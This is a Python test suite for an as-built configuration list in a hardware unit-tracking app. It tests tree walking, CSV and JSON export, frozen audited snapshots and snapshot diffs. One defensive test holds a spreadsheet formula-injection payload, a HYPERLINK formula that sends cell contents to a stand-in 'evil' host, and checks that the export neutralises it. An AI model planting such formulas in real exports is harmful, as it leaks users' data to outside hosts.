"""ABCL — the as-built configuration list of a unit (ADR-0038).

A deep tree (device -> board -> module -> sim) is the fixture: the live
list, its determinism, its downloads, frozen snapshots (immutable, one
audit row each), and the diff between two snapshots or a snapshot and
the live tree. Secrets appear only as a count.
"""

from __future__ import annotations

import csv
import io
import json
from uuid import UUID

import pytest
from sqlalchemy import func, select, text
from sqlalchemy.exc import DBAPIError

from app.domain.audit.models import AuditLog
from app.domain.units import abcl as abcl_service
from app.domain.units import service as units_service
from app.domain.units.models import Unit, UnitAbclSnapshot

SHA_A = "a" * 64
SHA_B = "b" * 64


def _part(client, name, mpn=None, manufacturer=None) -> str:
    body = {"name": name, "part_type": "local"}
    if mpn:
        body["mpn"] = mpn
    if manufacturer:
        body["manufacturer"] = manufacturer
    r = client.post("/api/parts", json=body)
    assert r.status_code == 201, r.text
    return r.json()["data"]["id"]


def _unit(client, part_id, kind, **extra) -> dict:
    r = client.post("/api/units", json={"part_id": part_id, "kind": kind, **extra})
    assert r.status_code == 201, r.text
    return r.json()["data"]


def _install(client, parent, child) -> None:
    r = client.post(f"/api/units/{parent}/install", json={"child_unit_id": child})
    assert r.status_code == 200, r.text


def _event(client, unit_id, kind, payload) -> None:
    r = client.post(f"/api/units/{unit_id}/events", json={"kind": kind, "payload": payload})
    assert r.status_code == 201, r.text


@pytest.fixture
def tree(authed_client):
    c = authed_client
    parts = {
        "device": _part(c, "Gateway", mpn="GW-1", manufacturer="ACME"),
        "board": _part(c, "Main board", mpn="MB-2", manufacturer="JLC"),
        "module": _part(c, "LTE modem", mpn="BG95-M3", manufacturer="Quectel"),
        "sim": _part(c, "IoT SIM", mpn="SIM-1", manufacturer="1NCE"),
    }
    units = {k: _unit(c, parts[k], k if k != "sim" else "sim", hw_revision="r1") for k in parts}
    _install(c, units["module"]["id"], units["sim"]["id"])
    _install(c, units["board"]["id"], units["module"]["id"])
    _install(c, units["device"]["id"], units["board"]["id"])
    for key, kind, value in (
        ("board", "mcu_uid", "UID-1"),
        ("module", "imei", "3550001"),
        ("sim", "iccid", "8988001"),
    ):
        r = c.post(
            f"/api/units/{units[key]['id']}/identifiers", json={"kind": kind, "value": value}
        )
        assert r.status_code == 201, r.text
    _event(c, units["board"]["id"], "fw_flashed", {"fw_version": "1.2.0", "fw_image_sha256": SHA_A})
    _event(c, units["board"]["id"], "modification", {"text": "R12 replaced with 4k7"})
    return {"parts": parts, "units": units}


def _abcl(client, unit_id) -> dict:
    r = client.get(f"/api/units/{unit_id}/abcl")
    assert r.status_code == 200, r.text
    return r.json()["data"]


# --- live ABCL --------------------------------------------------------------------


def test_live_abcl_walks_the_whole_tree(authed_client, tree):
    u = tree["units"]
    data = _abcl(authed_client, u["device"]["id"])

    header = data["header"]
    assert header["unit_id"] == u["device"]["id"]
    assert header["serial"] == u["device"]["code"]
    assert header["part"]["name"] == "Gateway"
    assert header["generated_at"]
    assert header["generated_by"]["user_id"]
    assert header["item_count"] == 4

    items = data["items"]
    assert [i["kind"] for i in items] == ["device", "board", "module", "sim"]
    assert [i["depth"] for i in items] == [0, 1, 2, 3]
    order = ("device", "board", "module", "sim")
    assert [i["serial"] for i in items] == [u[k]["code"] for k in order]
    assert items[0]["parent_unit_id"] is None
    assert items[3]["parent_unit_id"] == u["module"]["id"]

    board = items[1]
    assert board["part"] == {
        "id": tree["parts"]["board"], "name": "Main board", "mpn": "MB-2", "manufacturer": "JLC"
    }
    assert board["hw_revision"] == "r1"
    assert board["fw_version"] == "1.2.0"
    assert board["fw_image_sha256"] == SHA_A
    assert board["identifiers"] == [{"kind": "mcu_uid", "value": "UID-1"}]
    assert [m["text"] for m in board["modifications"]] == ["R12 replaced with 4k7"]
    assert board["modifications"][0]["by"]["user_id"]
    assert board["modifications"][0]["occurred_at"]
    assert board["installed_since"]
    assert items[0]["installed_since"] is None
    assert items[3]["identifiers"] == [{"kind": "iccid", "value": "8988001"}]
    assert all(i["secrets_count"] == 0 for i in items)


def test_abcl_of_a_subtree_starts_at_that_unit(authed_client, tree):
    data = _abcl(authed_client, tree["units"]["module"]["id"])
    assert [i["kind"] for i in data["items"]] == ["module", "sim"]
    assert [i["depth"] for i in data["items"]] == [0, 1]


def test_siblings_are_ordered_deterministically(authed_client, tree):
    c = authed_client
    dev = tree["units"]["device"]["id"]
    extra = [_unit(c, tree["parts"]["sim"], "sim") for _ in range(3)]
    for x in reversed(extra):
        _install(c, dev, x["id"])
    first = _abcl(c, dev)
    second = _abcl(c, dev)
    first["header"].pop("generated_at")
    second["header"].pop("generated_at")
    assert first == second
    depth1 = [i for i in first["items"] if i["depth"] == 1]
    keys = [(i["kind"], i["part"]["name"].lower(), i["serial"]) for i in depth1]
    assert keys == sorted(keys)


def test_by_code_lookup(authed_client, tree):
    code = tree["units"]["device"]["code"]
    r = authed_client.get(f"/api/units/by-code/{code}/abcl")
    assert r.status_code == 200, r.text
    assert r.json()["data"]["header"]["unit_id"] == tree["units"]["device"]["id"]


def test_secrets_appear_only_as_a_count(authed_client, tree, db):
    board_id = UUID(tree["units"]["board"]["id"])
    unit = db.get(Unit, board_id)
    units_service.record_event(
        db,
        workspace_id=unit.workspace_id,
        unit=unit,
        kind="secret_added",
        payload={"label": "mcu-key", "ciphertext": "AGE-SECRET-CIPHERTEXT", "recipients": 2},
        actor=units_service.Actor(user_id=None),
    )
    db.commit()
    data = _abcl(authed_client, tree["units"]["device"]["id"])
    board = next(i for i in data["items"] if i["unit_id"] == str(board_id))
    assert board["secrets_count"] == 1
    blob = json.dumps(data)
    assert "AGE-SECRET-CIPHERTEXT" not in blob
    assert "mcu-key" not in blob


def test_csv_and_json_downloads(authed_client, tree):
    dev = tree["units"]["device"]["id"]
    r = authed_client.get(f"/api/units/{dev}/abcl?format=csv")
    assert r.status_code == 200
    assert r.headers["content-type"].startswith("text/csv")
    assert "attachment" in r.headers["content-disposition"]
    rows = list(csv.DictReader(io.StringIO(r.text)))
    assert [row["kind"] for row in rows] == ["device", "board", "module", "sim"]
    assert rows[1]["identifiers"] == "mcu_uid=UID-1"
    assert rows[1]["fw_version"] == "1.2.0"
    assert rows[2]["depth"] == "2"

    r = authed_client.get(f"/api/units/{dev}/abcl?format=json")
    assert r.status_code == 200
    assert "attachment" in r.headers["content-disposition"]
    assert r.json()["header"]["unit_id"] == dev


def test_csv_neutralises_formula_cells(authed_client):
    """Bench- and distributor-supplied text must not run as a spreadsheet formula."""
    c = authed_client
    part = _part(c, "=HYPERLINK(\"https://evil/?\"&A2,\"x\")", mpn="+MPN", manufacturer="@Acme")
    dev = _unit(c, part, "device", hw_revision="-r1")["id"]
    _event(c, dev, "fw_flashed", {"fw_version": "=1+1"})
    rows = list(csv.DictReader(io.StringIO(c.get(f"/api/units/{dev}/abcl?format=csv").text)))
    row = rows[0]
    assert row["part_name"].startswith("'=HYPERLINK(")
    assert (row["mpn"], row["manufacturer"]) == ("'+MPN", "'@Acme")
    assert (row["hw_revision"], row["fw_version"]) == ("'-r1", "'=1+1")
    assert row["depth"] == "0" and row["kind"] == "device"


def test_unknown_format_is_422(authed_client, tree):
    r = authed_client.get(f"/api/units/{tree['units']['device']['id']}/abcl?format=xml")
    assert r.status_code == 422


# --- snapshots ---------------------------------------------------------------------


def _snapshot(client, unit_id, reason="shipped") -> dict:
    r = client.post(f"/api/units/{unit_id}/abcl/snapshots", json={"reason": reason})
    assert r.status_code == 201, r.text
    return r.json()["data"]


def test_snapshots_are_versioned_and_audited(authed_client, tree, db):
    dev = tree["units"]["device"]["id"]
    before = db.execute(select(func.count()).select_from(AuditLog)).scalar_one()
    s1 = _snapshot(authed_client, dev, "shipped to ACME")
    s2 = _snapshot(authed_client, dev, "after repair")
    assert (s1["version"], s2["version"]) == (1, 2)
    assert s1["reason"] == "shipped to ACME"
    assert s1["content"]["header"]["item_count"] == 4
    after = db.execute(select(func.count()).select_from(AuditLog)).scalar_one()
    assert after == before + 2
    row = db.execute(
        select(AuditLog).where(AuditLog.action == "unit.abcl_snapshot_taken")
        .order_by(AuditLog.created_at.desc()).limit(1)
    ).scalar_one()
    assert row.target_ids == [UUID(dev)]
    assert row.comment == "version=2"

    listing = authed_client.get(f"/api/units/{dev}/abcl/snapshots").json()["data"]
    assert [s["version"] for s in listing] == [2, 1]
    assert "content" not in listing[0]
    assert listing[0]["item_count"] == 4

    got = authed_client.get(f"/api/units/{dev}/abcl/snapshots/1").json()["data"]
    assert got["content"] == s1["content"]
    assert authed_client.get(f"/api/units/{dev}/abcl/snapshots/9").status_code == 404

    r = authed_client.get(f"/api/units/{dev}/abcl/snapshots/1?format=csv")
    assert r.status_code == 200 and r.headers["content-type"].startswith("text/csv")


def test_snapshot_is_frozen_while_the_unit_changes(authed_client, tree):
    dev = tree["units"]["device"]["id"]
    s1 = _snapshot(authed_client, dev)
    _event(authed_client, tree["units"]["board"]["id"], "fw_flashed", {"fw_version": "2.0.0"})
    got = authed_client.get(f"/api/units/{dev}/abcl/snapshots/1").json()["data"]
    board = got["content"]["items"][1]
    assert board["fw_version"] == "1.2.0"
    assert got["content"] == s1["content"]


def test_snapshots_are_immutable_in_the_database(authed_client, tree, db):
    dev = tree["units"]["device"]["id"]
    _snapshot(authed_client, dev)
    for stmt in (
        "UPDATE unit_abcl_snapshots SET reason = 'x'",
        "DELETE FROM unit_abcl_snapshots",
    ):
        with pytest.raises(DBAPIError):
            db.execute(text(stmt))
        db.rollback()
    assert db.execute(select(func.count()).select_from(UnitAbclSnapshot)).scalar_one() == 1


def test_snapshots_go_with_their_unit_on_hard_delete(authed_client, tree, db):
    sim = tree["units"]["sim"]["id"]
    _snapshot(authed_client, sim)
    db.execute(text("DELETE FROM units WHERE id = :id"), {"id": sim})
    db.commit()
    assert db.execute(select(func.count()).select_from(UnitAbclSnapshot)).scalar_one() == 0


def test_reason_is_bounded(authed_client, tree):
    r = authed_client.post(
        f"/api/units/{tree['units']['device']['id']}/abcl/snapshots", json={"reason": "x" * 501}
    )
    assert r.status_code == 422


def test_moving_to_a_customer_or_site_suggests_a_snapshot(authed_client, tree):
    c = authed_client
    dev = tree["units"]["device"]["id"]
    site = c.post("/api/places", json={"name": "Pump 3", "kind": "site"}).json()["data"]["id"]
    repair = c.post("/api/places", json={"name": "Fixer", "kind": "repair"}).json()["data"]["id"]
    r = c.post(f"/api/units/{dev}/move", json={"place_id": site})
    assert r.status_code == 200, r.text
    assert r.json()["data"]["abcl_snapshot_suggested"] is True
    r = c.post(f"/api/units/{dev}/move", json={"place_id": repair})
    assert r.json()["data"]["abcl_snapshot_suggested"] is False


# --- diff -------------------------------------------------------------------------


def test_diff_snapshot_against_live_after_a_swap_and_a_flash(authed_client, tree):
    c = authed_client
    u = tree["units"]
    dev = u["device"]["id"]
    _snapshot(c, dev)
    new_sim = _unit(c, tree["parts"]["sim"], "sim")
    r = c.post(f"/api/units/{u['module']['id']}/remove", json={"child_unit_id": u["sim"]["id"]})
    assert r.status_code == 200, r.text
    _install(c, u["module"]["id"], new_sim["id"])
    _event(c, u["board"]["id"], "fw_flashed", {"fw_version": "1.3.0", "fw_image_sha256": SHA_B})
    c.post(f"/api/units/{u['module']['id']}/state", json={"state": "tested"})

    r = c.get(f"/api/units/{dev}/abcl/diff?from=1")
    assert r.status_code == 200, r.text
    d = r.json()["data"]
    assert d["from"]["version"] == 1 and d["to"]["live"] is True
    assert [a["unit_id"] for a in d["added"]] == [new_sim["id"]]
    assert [x["unit_id"] for x in d["removed"]] == [u["sim"]["id"]]
    assert d["fw_changes"] == [
        {
            "unit_id": u["board"]["id"],
            "serial": u["board"]["code"],
            "from": {"fw_version": "1.2.0", "fw_image_sha256": SHA_A},
            "to": {"fw_version": "1.3.0", "fw_image_sha256": SHA_B},
        }
    ]
    changed = {x["unit_id"]: x["changes"] for x in d["changed"]}
    assert changed[u["module"]["id"]]["state"] == {"from": "received", "to": "tested"}
    assert set(changed[u["board"]["id"]]) == {"fw_version", "fw_image_sha256"}


def test_diff_between_two_snapshots_and_identical_is_empty(authed_client, tree):
    c = authed_client
    dev = tree["units"]["device"]["id"]
    _snapshot(c, dev)
    _snapshot(c, dev)
    d = c.get(f"/api/units/{dev}/abcl/diff?from=1&to=2").json()["data"]
    assert d["added"] == d["removed"] == d["changed"] == d["fw_changes"] == []
    _event(c, tree["units"]["sim"]["id"], "modification", {"text": "trimmed"})
    _snapshot(c, dev)
    d = c.get(f"/api/units/{dev}/abcl/diff?from=2&to=3").json()["data"]
    assert list(d["changed"][0]["changes"]) == ["modifications"]
    assert c.get(f"/api/units/{dev}/abcl/diff?from=1&to=7").status_code == 404
    assert c.get(f"/api/units/{dev}/abcl/diff?from=1&to=bogus").status_code == 422


def test_pure_diff_reports_moves_inside_the_tree():
    def item(uid, parent, depth):
        return {
            "unit_id": uid, "parent_unit_id": parent, "depth": depth, "serial": uid.upper(),
            "kind": "board", "part": {"id": None, "name": "x", "mpn": None, "manufacturer": None},
            "hw_revision": None, "state": "received", "fw_version": None,
            "fw_image_sha256": None, "identifiers": [], "modifications": [],
            "installed_since": None, "secrets_count": 0,
        }

    a = {"items": [item("d", None, 0), item("b", "d", 1), item("c", "b", 2)]}
    b = {"items": [item("d", None, 0), item("b", "d", 1), item("c", "d", 1)]}
    out = abcl_service.diff(a, b)
    assert out["changed"] == [
        {
            "unit_id": "c", "serial": "C",
            "changes": {"parent_unit_id": {"from": "b", "to": "d"}, "depth": {"from": 2, "to": 1}},
        }
    ]
